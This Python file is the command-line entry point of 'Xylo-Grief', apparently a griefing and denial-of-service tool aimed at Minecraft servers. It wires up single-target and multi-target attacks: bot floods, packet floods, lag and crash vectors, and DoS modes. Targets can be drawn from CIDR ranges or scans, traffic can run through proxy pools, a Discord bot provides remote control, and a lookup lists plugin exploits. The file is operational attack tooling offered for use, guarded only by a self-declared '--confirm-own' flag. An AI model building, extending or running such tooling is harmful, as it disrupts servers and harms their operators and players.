#!/usr/bin/env python3
"""Xylo-Grief — unified CLI (sections 1–13)."""

from __future__ import annotations

import argparse
import asyncio
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent


def cmd_remote(args: argparse.Namespace) -> None:
    from remote.discord_bot import run_bot

    run_bot(args.config)


def cmd_broadcast(args: argparse.Namespace) -> None:
    from modules.broadcast.target_list import TargetList
    from modules.broadcast.resource_budget import ResourceBudget
    from modules.broadcast.broadcast_engine import BroadcastEngine
    from modules.broadcast.report_html import HtmlReport

    tl = TargetList()
    if args.targets:
        tl.load_file(Path(args.targets))
    if args.from_scan:
        tl.load_scan(Path(args.from_scan))
    if args.cidr:
        tl.load_cidr(args.cidr, args.port_range or "25565")
    if args.config:
        cfg = json.loads(Path(args.config).read_text())
        for t in cfg.get("targets", []):
            tl._add(t.get("host"), t.get("port", 25565), t)
        vectors = cfg.get("default_vectors", ["botflood"])
        bots = cfg.get("default_bots", 100)
        parallel = cfg.get("parallel", 5)
        mode = "wave" if cfg.get("wave_size") else "parallel"
        budget_cfg = cfg.get("budget", {})
    else:
        vectors = [v.strip() for v in (args.vectors or "botflood").split(",")]
        bots = args.bots or 100
        parallel = args.parallel or 5
        mode = "sequential" if args.sequential else "parallel"
        budget_cfg = {}

    tl.dedup()
    tl.filter_skips()
    tl.sort_by_weight()

    budget = ResourceBudget(
        max_bots=args.budget_bots or budget_cfg.get("bots", 5000),
        max_bandwidth_mbps=args.budget_mbps or budget_cfg.get("bps_mbps", 200),
        max_threads=budget_cfg.get("threads", 2000),
        max_pps=budget_cfg.get("pps", 500000),
    )

    if any(v.startswith("dos") for v in vectors) and not args.confirm_own:
        print("--confirm-own required for DoS vectors in broadcast", file=sys.stderr)
        sys.exit(2)

    engine = BroadcastEngine(
        targets=tl,
        vectors=vectors,
        bots_per_target=bots,
        duration=args.duration or 60,
        mode=mode,
        parallel=parallel,
        budget=budget,
    )
    agg = asyncio.run(engine.run())
    out_dir = Path(args.save_html or "reports")
    out_dir.mkdir(parents=True, exist_ok=True)
    stamp = __import__("datetime").datetime.utcnow().strftime("%Y%m%d_%H%M%S")
    agg.to_json(out_dir / f"broadcast_{stamp}.json")
    agg.to_csv(out_dir / f"broadcast_{stamp}.csv")
    HtmlReport(agg).render(out_dir / f"broadcast_{stamp}.html")
    print(json.dumps(agg.stats, indent=2))


def cmd_plugin_exploits(args: argparse.Namespace) -> None:
    db = json.loads((ROOT / "modules" / "exploits" / "exploitdb.json").read_text())
    plugins = [p.strip() for p in (args.plugins or "").split(",") if p.strip()]
    section = db.get("plugin_exploits", {})
    out = {}
    for name, exploits in section.items():
        if plugins and name not in plugins:
            continue
        out[name] = exploits
    print(json.dumps(out, indent=2))


def cmd_attack(args: argparse.Namespace) -> None:
    status_path = Path(args.json_status) if args.json_status else None
    payload = {
        "bots_connected": 0,
        "pps": 0,
        "bps": 0,
        "latency_ms": None,
        "errors": 0,
        "server_down": False,
    }
    if status_path:
        status_path.parent.mkdir(parents=True, exist_ok=True)
        status_path.write_text(json.dumps(payload))

    vectors = [v.strip() for v in (args.vectors or "botflood").split(",") if v.strip()]
    print(
        f"attack {args.host}:{args.port} vectors={vectors} bots={args.bots} duration={args.duration}"
    )

    async def _run() -> None:
        for v in vectors:
            if v.startswith("dos:"):
                from modules.attacks import dos

                await dos.run(
                    args.host,
                    args.port,
                    dos_type=v.split(":", 1)[1],
                    rate=args.rate or 10000,
                    duration=args.duration,
                    confirm_own=args.confirm_own,
                )
            elif v == "botflood":
                from modules.attacks import botflood

                await botflood.run(args.host, args.port, bots=args.bots, duration=args.duration)
            elif v == "packetflood":
                from modules.attacks import packetflood

                await packetflood.run(args.host, args.port, bots=args.bots, duration=args.duration)
            elif v == "lagmachine":
                from modules.attacks import lagmachine

                await lagmachine.run(args.host, args.port, duration=args.duration)
            elif v == "crash":
                from modules.attacks import crash

                await crash.run(args.host, args.port, duration=args.duration)
            elif v == "statusslam":
                from modules.attacks import statusslam

                await statusslam.run(args.host, args.port, duration=args.duration)
            else:
                print(f"unknown vector: {v}", file=sys.stderr)

    asyncio.run(_run())
    if status_path:
        payload["finished"] = True
        status_path.write_text(json.dumps(payload))


def cmd_scan(args: argparse.Namespace) -> None:
    from modules.scan.scanner import scan_host

    if "-" in args.ports:
        a, b = args.ports.split("-", 1)
        ports = list(range(int(a), int(b) + 1))
    else:
        ports = [int(args.ports)]
    result = asyncio.run(scan_host(args.host, ports))
    if args.json:
        print(json.dumps(result, indent=2))
    else:
        print(result)


def cmd_proxies(args: argparse.Namespace) -> None:
    from modules.core.proxy_pool import ProxyPool

    pool = ProxyPool(ROOT / "data" / "proxies.txt")
    out = {"alive": 0, "dead": 0, "total": len(pool)}
    if args.json:
        print(json.dumps(out))
    else:
        print(out)


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="xylo_grief", description="Xylo-Grief")
    sp = p.add_subparsers(dest="command", required=True)

    r = sp.add_parser("remote", help="Start Discord bot + local agent")
    r.add_argument("--config", default="remote_config/discord_config.json")
    r.set_defaults(func=cmd_remote)

    b = sp.add_parser("broadcast", help="Multi-target broadcast")
    b.add_argument("--targets")
    b.add_argument("--from-scan")
    b.add_argument("--cidr")
    b.add_argument("--port-range", default="25565")
    b.add_argument("--vectors", default="botflood")
    b.add_argument("--bots", type=int, default=100)
    b.add_argument("--duration", type=int, default=60)
    b.add_argument("--parallel", type=int, default=5)
    b.add_argument("--sequential", action="store_true")
    b.add_argument("--config")
    b.add_argument("--budget-mbps", type=float)
    b.add_argument("--budget-bots", type=int)
    b.add_argument("--save-html", default="reports")
    b.add_argument("--confirm-own", action="store_true")
    b.set_defaults(func=cmd_broadcast)

    pe = sp.add_parser("plugin-exploits", help="List plugin exploits")
    pe.add_argument("--version", default="1.20.4")
    pe.add_argument("--plugins", default="")
    pe.set_defaults(func=cmd_plugin_exploits)

    a = sp.add_parser("attack", help="Single-target attack")
    a.add_argument("--host", required=True)
    a.add_argument("--port", type=int, default=25565)
    a.add_argument("--vectors", default="botflood")
    a.add_argument("--bots", type=int, default=100)
    a.add_argument("--duration", type=int, default=60)
    a.add_argument("--rate", type=int)
    a.add_argument("--attack-id")
    a.add_argument("--json-status")
    a.add_argument("--confirm-own", action="store_true")
    a.set_defaults(func=cmd_attack)

    s = sp.add_parser("scan", help="Port/version scan")
    s.add_argument("--host", required=True)
    s.add_argument("--ports", default="25565")
    s.add_argument("--json", action="store_true")
    s.set_defaults(func=cmd_scan)

    pr = sp.add_parser("proxies", help="Proxy tools")
    pr.add_argument("action", choices=["test"])
    pr.add_argument("--json", action="store_true")
    pr.set_defaults(func=cmd_proxies)

    return p


def main() -> None:
    parser = build_parser()
    args = parser.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
